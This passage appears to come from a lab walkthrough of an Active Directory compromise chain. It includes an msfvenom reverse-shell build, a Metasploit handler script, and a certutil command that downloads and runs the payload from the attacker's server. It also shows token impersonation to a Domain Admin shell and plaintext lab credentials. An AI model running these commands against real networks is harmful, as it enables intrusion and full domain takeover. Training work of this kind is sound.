**Evidence:** live `--loggedon-users` line `NETEXEC\johna  logon_server: DC01`; live `--qwinsta` line `RDP-Tcp#0  NETEXEC\johna  2  10.1.91.233  Active`; High-integrity token ID 7; `whoami` as impersonated user returned `netexec\johna`; LSA secrets contain `johna`’s cached `DCC2`; LDAP and BloodHound both put `johna` in `Domain Admins`. See [`live-johna-logon.txt`](evidence/05-impersonation/live-johna-logon.txt) and [`impersonate-whoami.txt`](evidence/06-continuation/impersonate-whoami.txt).

The earlier blocked-session evidence is kept at [`loggedon-and-qwinsta.txt`](evidence/05-impersonation/loggedon-and-qwinsta.txt), [`lsa-dpapi.txt`](evidence/05-impersonation/lsa-dpapi.txt), and [`johna-dcc2-crack.txt`](evidence/05-impersonation/johna-dcc2-crack.txt). The `johna` DCC2 hash did not crack in the 10k common-password list, the first 200,000 `rockyou.txt` entries, or the first 1M `rockyou.txt` entries; no plaintext `johna` password was needed because the live token was available.

## Lesson 22 — Reverse Shell Payload Setup

**Why:** Build a Windows reverse-shell executable pointed at the Kali VPN IP so that, when executed as `johna` on FS01, it connects back to our Metasploit handler.

```bash
msfvenom -p windows/x64/shell_reverse_tcp \
  LHOST=10.200.154.2 LPORT=4444 \
  -f exe -o /tmp/hal-shell.exe
```

Actual output:

```text
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of exe file: 7680 bytes
Saved as: /tmp/hal-shell.exe

$ sha256sum /tmp/hal-shell.exe
d5fa3e095eedb94a065c17c95e0cafd597d27a95fc564f11ff8035ff433eca02  /tmp/hal-shell.exe
```

The generated lab artifact is saved at [`evidence/06-continuation/hal-shell.exe`](evidence/06-continuation/hal-shell.exe). Evidence: [`payload-generation.txt`](evidence/06-continuation/payload-generation.txt).

## Lesson 23 — Metasploit Listener Setup

**Why:** Start `exploit/multi/handler` with the same payload, `LHOST`, and `LPORT` so the reverse connection is caught and turned into an interactive shell session.

Resource script [`evidence/06-continuation/handler.rc`](evidence/06-continuation/handler.rc):

```text
use exploit/multi/handler
set payload windows/x64/shell_reverse_tcp
set LHOST 10.200.154.2
set LPORT 4444
set ExitOnSession false
exploit -j
sleep 55
sessions -l
sessions -i 1 -c "whoami & hostname & whoami /groups"
sleep 5
sessions -k 1
sleep 2
exit -y
```

```bash
msfconsole -q -r /tmp/hal-handler2.rc
```

Actual output:

```text
resource (/tmp/hal-handler2.rc)> use exploit/multi/handler
resource (/tmp/hal-handler2.rc)> set payload windows/x64/shell_reverse_tcp
payload => windows/x64/shell_reverse_tcp
resource (/tmp/hal-handler2.rc)> set LHOST 10.200.154.2
LHOST => 10.200.154.2
resource (/tmp/hal-handler2.rc)> set LPORT 4444
LPORT => 4444
resource (/tmp/hal-handler2.rc)> set ExitOnSession false
ExitOnSession => false
resource (/tmp/hal-handler2.rc)> exploit -j
[*] Exploit running as background job 0.
[*] Started reverse TCP handler on 10.200.154.2:4444
```

The listener was confirmed on `10.200.154.2:4444` before triggering the payload. Evidence: [`metasploit-callback.txt`](evidence/06-continuation/metasploit-callback.txt).

## Lesson 24 — Hosting Our Payload

**Why:** FS01 cannot reach a local file on Kali directly; hosting the payload over HTTP gives the impersonated `cmd.exe` a simple download URL.

```bash
# On Kali, serving /tmp on all interfaces
python3 -m http.server 8080 --directory /tmp
```

The server was confirmed reachable locally:

```text
$ curl -sS -I http://10.200.154.2:8080/hal-shell.exe
HTTP/1.0 200 OK
Server: SimpleHTTP/0.6 Python/3.14.8
Content-type: application/x-msdos-program
Content-Length: 7680
Last-Modified: Thu, 31 Dec 2026 05:14:38 GMT
```

Triggering the download and execution on FS01 as `johna`:

```bash
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' \
  -M impersonate -o 'TOKEN=7' \
  'EXEC=cmd.exe /c certutil -urlcache -split -f http://10.200.154.2:8080/hal-shell.exe C:\Windows\Temp\hal-shell.exe & C:\Windows\Temp\hal-shell.exe'
```

Actual output:

```text
IMPERSONATE  10.1.131.22  445  FS01  [*] Uploading Impersonate.exe
IMPERSONATE  10.1.131.22  445  FS01  [+] Impersonate binary successfully uploaded
IMPERSONATE  10.1.131.22  445  FS01  [*] Executing cmd.exe /c certutil -urlcache -split -f http://10.200.154.2:8080/hal-shell.exe C:\Windows\Temp\hal-shell.exe & C:\Windows\Temp\hal-shell.exe as NETEXEC/johna
```

The command timed out on the NetExec side because the reverse-shell process stayed in the foreground; the callback itself succeeded. The HTTP server log proves the download came from FS01:

```text
10.1.131.22 - - [31/Dec/2026 10:47:03] "GET /hal-shell.exe HTTP/1.1" 200 -
10.1.131.22 - - [31/Dec/2026 10:47:04] "GET /hal-shell.exe HTTP/1.1" 200 -
```

Evidence: [`trigger-callback.txt`](evidence/06-continuation/trigger-callback.txt) and [`http-server.log`](evidence/06-continuation/http-server.log).

## Lesson 25 — Getting our Callback

**Why:** Confirm that the payload reached Kali and that the resulting shell is running in the impersonated Domain Admin context.

Actual Metasploit output:

```text
[*] Command shell session 1 opened (10.200.154.2:4444 -> 10.1.131.22:50012) at 2026-12-31 10:47:10 +0530

resource (/tmp/hal-handler2.rc)> sessions -l
Active sessions
===============
  Id  Name  Type               Information                                                      Connection
  --  ----  ----               -----------                                                      ----------
  1         shell x64/windows  Shell Banner: Microsoft Windows [Version 10.0.17763.5458] -----  10.200.154.2:4444 -> 10.1.131.22:50012 (10.1.131.22)

resource (/tmp/hal-handler2.rc)> sessions -i 1 -c "whoami & hostname & whoami /groups"
[*] Running 'whoami & hostname & whoami /groups' on shell session 1 (10.1.131.22)
netexec\johna
fs01
```

Group output from the same shell:

```text
GROUP INFORMATION
-----------------
BUILTIN\Administrators                         Alias            S-1-5-32-544      Mandatory group, Enabled by default, Enabled group, Group owner
NT AUTHORITY\Authenticated Users               Well-known group S-1-5-11          Mandatory group, Enabled by default, Enabled group
NETEXEC\Domain Admins                          Group            S-1-5-21-...-512  Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level           Label            S-1-16-12288
```

**Lesson answer:** the callback landed as `netexec\johna` on `fs01`, in `NETEXEC\Domain Admins` and `BUILTIN\Administrators` with High integrity. Evidence: [`metasploit-callback.txt`](evidence/06-continuation/metasploit-callback.txt).

## Lesson 26 — You win!

**Why:** This is the end of the chain: a plain domain user (`johnh`) escalated through BloodHound, Kerberoasting, MSSQL plaintext credentials, FS01 local administrator access, and token impersonation of a Domain Admin RDP session to a High-integrity Domain Admin shell on FS01.

Final proof:

```text
session 1: shell x64/windows (10.1.131.22)
whoami  -> netexec\johna
hostname -> fs01
groups  -> NETEXEC\Domain Admins, BUILTIN\Administrators
integrity -> High Mandatory Level
```

**Cleanup note:** The payload was uploaded to `C:\Windows\Temp\hal-shell.exe`. The session was killed from Metasploit (`sessions -k 1`), and cleanup was issued via the impersonated token (`cmd.exe /c del /f C:\Windows\Temp\hal-shell.exe`), but the lab link became filtered again before the deletion result could be captured. The lab is disposable; tear down/reset the VMs to guarantee removal. See [`cleanup.txt`](evidence/06-continuation/cleanup.txt).

---

## BloodHound analysis

### Owned principals

The imported ZIP does not set BloodHound’s `owned` property for the accounts. For this walkthrough, the manually tracked principals are:

- `johnh@NETEXEC.LAB` — initial domain user, no local admin edge.
- `sqlsvc@NETEXEC.LAB` — Kerberoastable service account, cracked password.
- `benjaminm@NETEXEC.LAB` — `FSAdmins` member and FS01 local administrator.

### Domain Admins

Direct membership from `groups.json`:

| Group | Members |
|---|---|
| `DOMAIN ADMINS@NETEXEC.LAB` | `JOHNA@NETEXEC.LAB`, `ADMINISTRATOR@NETEXEC.LAB` |
| `FSADMINS@NETEXEC.LAB` | `BENJAMINM@NETEXEC.LAB` |

### Kerberoastable users

- `SQLSVC@NETEXEC.LAB` — `MSSQLSvc/fs01.netexec.lab:1433`.
- `KRBTGT@NETEXEC.LAB` — `kadmin/changepw`; disabled built-in account and not a usable target.

### FSAdmins → FS01

The graph data does not contain `LocalAdmins` results, but the live FS01 command `net localgroup Administrators` lists both `NETEXEC\Domain Admins` and `NETEXEC\FSAdmins`. Therefore the verified chain is:

```text
benjaminm → member of FSAdmins → member of FS01 local Administrators → Pwn3d! on FS01
```

### Sessions and local-admin edges

- FS01 sessions: collected, zero results.
- SQL01 sessions: collected, zero results.
- DC01 sessions: collected, zero results.
- LocalAdmins collections are absent/null in the exported JSON, so no BloodHound `AdminTo` edges can be cited from this ZIP.
- The exported BloodHound ZIP was collected before any live `johna` session appeared, so it shows zero sessions.
- During the earlier blocked capture, live `--loggedon-users` and `--qwinsta` on FS01 also showed no active `johna` session.
- FS01 LSA secrets independently contained cached DCC2 credentials for `labadmin`, `benjaminm`, and `johna`, confirming a prior cached domain logon for `johna` on FS01.
- On the successful live continuation, `--loggedon-users` showed `NETEXEC\johna  logon_server: DC01` and `--qwinsta` showed `RDP-Tcp#0  NETEXEC\johna  2  10.1.91.233  Active`; `-M impersonate` listed High-integrity token ID 7.

### Shortest path implication

BloodHound’s exported graph does not contain the live session or local-admin edges needed for a complete shortest-path query, but the verified manual chain is:

```text
johnh -> bloodhound loot -> sqlsvc TGS-REP -> letme1n -> SQL01 users.credentials
      -> benjaminm -> FSAdmins -> FS01 local Administrators -> Pwn3d! -> FS01 LSA secrets
      -> johna DCC2 + Domain Admins membership
      -> live RDP session from DC01 -> impersonate token 7
      -> whoami = netexec\johna -> reverse-shell callback on FS01 as Domain Admin
```

The intended BloodHound edge is effectively `FS01 -> johna` (session) and `johna -> Domain Admins`; because the ZIP was collected before the RDP session existed, those edges had to be verified live with NetExec rather than from the exported JSON.

### ADCS / ESC review

The collection found **33 certificate templates** and **one Enterprise CA**:

```text
NETEXEC-ADCS01-CA@NETEXEC.LAB
DNS host: adcs01.netexec.lab
Flags: 10
```

No ESC path is confirmed from this ZIP. An offline decode of the template ACLs shows **11 templates with `EnrolleeSuppliesSubject=true`** (`EnrollmentAgentOffline`, `WebServer`, `CA`, `SubCA`, `IPSecIntermediateOffline`, `OfflineRouter`, `CEPEncryption`, `ExchangeUser`, `ExchangeUserSignature`, `CrossCA`, `CAExchange`). Only `OfflineRouter` among them has a client-auth EKU, and its `Enroll` ACEs belong only to Domain Admins/Enterprise Admins — the same is true for the other `EnrolleeSuppliesSubject` templates, none of which grant low-privileged `Enroll` to Authenticated Users, Domain Users, or Domain Computers.

So no template combines `EnrolleeSuppliesSubject=true`, an authentication EKU, and a low-privileged enrollment ACE. That rules out the obvious ESC1 pattern from captured data, but Certipy was not executed live; do not report the template count itself as a vulnerability. Full offline output: [`evidence/06-continuation/adcs-offline-review.txt`](evidence/06-continuation/adcs-offline-review.txt).

**Next ADCS check (if revisiting):**

```bash
certipy find -u 'johnh' -p 'plzsubscribe' -dc-ip 10.1.91.233 -vulnerable -stdout
```

If Certipy is unavailable, mark ESC1–ESC8 as unverified.

## Screenshots

- [`01-original-live-session.png`](assets/screenshots/01-original-live-session.png) — native desktop capture of the live terminal during FS01 enumeration.
- [`02-original-live-session-secret-share.png`](assets/screenshots/02-original-live-session-secret-share.png) — native desktop capture of the terminal after the session check.
- [`02-kerberoast-and-crack-rendered.png`](assets/screenshots/02-kerberoast-and-crack-rendered.png) — rendered from the saved transcript, not a native desktop capture.
- [`03-fs01-foothold-rendered.png`](assets/screenshots/03-fs01-foothold-rendered.png) — rendered from the saved FS01 transcript.
- [`04-mssql-dump-rendered.png`](assets/screenshots/04-mssql-dump-rendered.png) — rendered from the saved MSSQL transcript.
- [`05-impersonation-check-rendered.png`](assets/screenshots/05-impersonation-check-rendered.png) — rendered from the saved session-check transcript.
- [`06-johna-logon-and-impersonate-rendered.png`](assets/screenshots/06-johna-logon-and-impersonate-rendered.png) — rendered from the live `--loggedon-users`, `--qwinsta`, token listing, and `whoami` transcript.
- [`07-callback-domain-admin-rendered.png`](assets/screenshots/07-callback-domain-admin-rendered.png) — rendered from the Metasploit handler/callback transcript.
- [`08-payload-http-trigger-rendered.png`](assets/screenshots/08-payload-http-trigger-rendered.png) — rendered from payload generation, HTTP download log, and impersonated trigger transcript.

The rendered images are included for readability and are explicitly labelled; they are not presented as original screen captures. The raw transcripts and raw Metasploit log are in [`evidence/05-impersonation/`](evidence/05-impersonation/) and [`evidence/06-continuation/`](evidence/06-continuation/).

## Troubleshooting

### NetExec schema mismatch

If NetExec reports a database schema mismatch for SMB or MSSQL, back up and remove only that workspace database, then rerun NetExec to recreate it:

```bash
cp ~/.nxc/workspaces/default/smb.db ~/nxc_smb.bak
rm -f ~/.nxc/workspaces/default/smb.db
cp ~/.nxc/workspaces/default/mssql.db ~/nxc_mssql.bak
rm -f ~/.nxc/workspaces/default/mssql.db
```

### zsh and angle brackets

zsh treats unquoted `<` and `>` as redirection. Never paste placeholder syntax such as angle-bracketed usernames into a zsh command. Use literal values and single-quote passwords.

### Passwords containing shell metacharacters

`benjaminm`’s password contains `&`, `%`, and `^`. Single quotes prevent shell interpretation:

```bash
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ'
```

### SQL01 versus FS01

- `10.1.175.26` = SQL01 = TCP 1433.
- `10.1.131.22` = FS01 = SMB only.

The `sqlsvc` SPN says `MSSQLSvc/fs01.netexec.lab:1433`, but the working MSSQL endpoint in this lab is SQL01 at `10.1.175.26`.

### Untrusted domain error

If a lab VM reports “The login is from an untrusted domain,” restart the lab VMs from the JHT control panel and wait for Active Directory services to settle before retrying.

### Intermittent filtered ports even with `tun0` up

During this run `tun0` showed `10.200.154.2/16` and a route for `10.1.0.0/16` via `10.200.0.1`, yet FS01/DC01/SQL01 ports alternated between open and `filtered`. `nxc` returned no output while filtered. The fix was to re-test reachability (`nc -zv`/`nmap -p 445`) and retry immediately when the lab VMs finished booting; the `johna` RDP session appeared only after the lab was fully started.

## Next steps

1. Independently validate ADCS with Certipy (`certipy find ... -vulnerable -stdout`) and update the ESC section with real results.
2. Confirm or reset the disposable lab VMs to guarantee removal of `C:\Windows\Temp\hal-shell.exe` (cleanup was issued but its output was not captured before the link dropped).
3. Optionally crack the `johna` DCC2 hash offline with a larger wordlist or rules; it was not needed for the live path.
4. Turn the chain into detections: SMB user-description password leaks, weak service-account passwords, plaintext credentials in SQL, FSAdmins local admin on FS01, and Domain Admin RDP sessions on member servers.

## Evidence index

| Path | Content |
|---|---|
| `evidence/01-orientation-and-enumeration/hosts-and-shares.txt` | Host discovery and denied null share enumeration |
| `evidence/01-orientation-and-enumeration/users-policy-shares.txt` | Users, password policy, `johnh` validation, FS01 share list |
| `evidence/01-orientation-and-enumeration/share-contents.txt` | `Everyone` and `Secret` directory listings |
| `evidence/01-orientation-and-enumeration/secret-note.txt` | Download and contents of `note.txt` |
| `evidence/02-bloodhound/bloodhound-collection.txt` | NetExec BloodHound collection |
| `evidence/02-bloodhound/DC01_10.1.91.233_2026-12-30_112716_bloodhound.zip` | BloodHound JSON export |
| `evidence/03-kerberoasting-and-mssql/kerberoast-and-crack.txt` | Kerberoast request and Hashcat crack |
| `evidence/03-kerberoasting-and-mssql/mssql.txt` | MSSQL validation and database dump |
| `evidence/04-fs01/fs01-foothold.txt` | FS01 admin proof, local group, logged-on users, SAM |
| `evidence/04-fs01/ldap-memberships.txt` | `benjaminm` and `johna` group membership |
| `evidence/05-impersonation/loggedon-and-qwinsta.txt` | Earlier session checks (before the RDP session appeared) |
| `evidence/05-impersonation/lsa-dpapi.txt` | LSA secrets and DPAPI alternative checks |
| `evidence/05-impersonation/live-johna-logon.txt` | Live `--loggedon-users`, `--qwinsta`, and token listing showing `johna` from `DC01` |
| `evidence/05-impersonation/johna-dcc2-crack.txt` | Unsuccessful quick DCC2 crack attempt |
| `evidence/05-impersonation/johna-dcc2-crack-1m.txt` | Unsuccessful 1M `rockyou.txt` DCC2 crack attempt |
| `evidence/06-continuation/network-check.txt` | Lab reachability and `johna` logon capture |
| `evidence/06-continuation/impersonate-whoami.txt` | Token ID 7 impersonation returning `netexec\johna` |
| `evidence/06-continuation/payload-generation.txt` | `msfvenom` payload generation and SHA-256 |
| `evidence/06-continuation/hal-shell.exe` | Generated lab-only reverse-shell payload |
| `evidence/06-continuation/handler.rc` | Metasploit multi/handler resource script |
| `evidence/06-continuation/metasploit-callback.txt` | Raw Metasploit handler, session, and `whoami`/groups output |
| `evidence/06-continuation/http-server.log` | HTTP GET for `hal-shell.exe` from `10.1.131.22` |
| `evidence/06-continuation/trigger-callback.txt` | NetExec impersonated download/execute output |
| `evidence/06-continuation/cleanup.txt` | Cleanup attempts (confirmation blocked by dropped link) |
| `evidence/06-continuation/adcs-offline-review.txt` | Offline ADCS template/ACL review |
